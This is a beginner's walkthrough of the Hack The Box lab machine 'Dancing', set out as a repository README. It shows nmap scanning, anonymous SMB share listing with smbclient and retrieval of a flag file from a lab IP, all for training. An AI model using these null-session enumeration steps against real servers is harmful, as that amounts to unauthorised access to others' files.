# Dancing-Write-up- Cybersecurity-learning-journey
I just solved Dancing on Hack The Box! https://lnkd.in/eRKvkuYD #HackTheBox #HTB #CyberSecurity #EthicalHacking #InfoSec #PenTesting

# Hack The Box - Dancing Writeup 


`htb-starting-point-writeups`

---

## Folder Structure




This repository contains my personal walkthroughs for Hack The Box Starting Point machines.

## Completed Machines
- Dancing

## Skills Practiced
- SMB enumeration
- Anonymous access
- Basic file retrieval
- Service analysis using Nmap

## Disclaimer
For educational purposes only.
```

---

## Dancing/writeup.md

````markdown
# Dancing - Hack The Box

## Target IP
10.129.1.12

---

## Enumeration
```bash
nmap -sV -sC 10.129.1.12
````

### Open Services

* SMB (445)

---

## SMB Share Enumeration

```bash
smbclient -L //10.129.1.12 -N
```

### Key Flag

* `-L` = List shares
* `-N` = Anonymous login

---

## Access WorkShares

```bash
smbclient //10.129.1.12/WorkShares -N
```

---

## Amy.J Folder

```bash
cd Amy.J
ls
get worknotes.txt
```

### Findings

```text
- start apache server on the linux machine
- secure the ftp server
- setup winrm on dancing
```

---

## James.P Folder

```bash
cd ..
cd James.P
ls
get flag.txt
```

---

## Read Flag

```bash
cat flag.txt
```

---

## Lessons Learned

* SMB enumeration
* Null session access
* Share discovery
* Recursive directory exploration
* Basic privilege path identification

````

---

## Git Commands
```bash
git init
git add .
git commit -m "Added HTB Dancing writeup"
git branch -M main
git remote add origin https://github.com/yourusername/htb-starting-point-writeups.git
git push -u origin main
````

---
https://lnkd.in/eRKvkuYD #HackTheBox #HTB #CyberSecurity #EthicalHacking #InfoSec #PenTesting

---

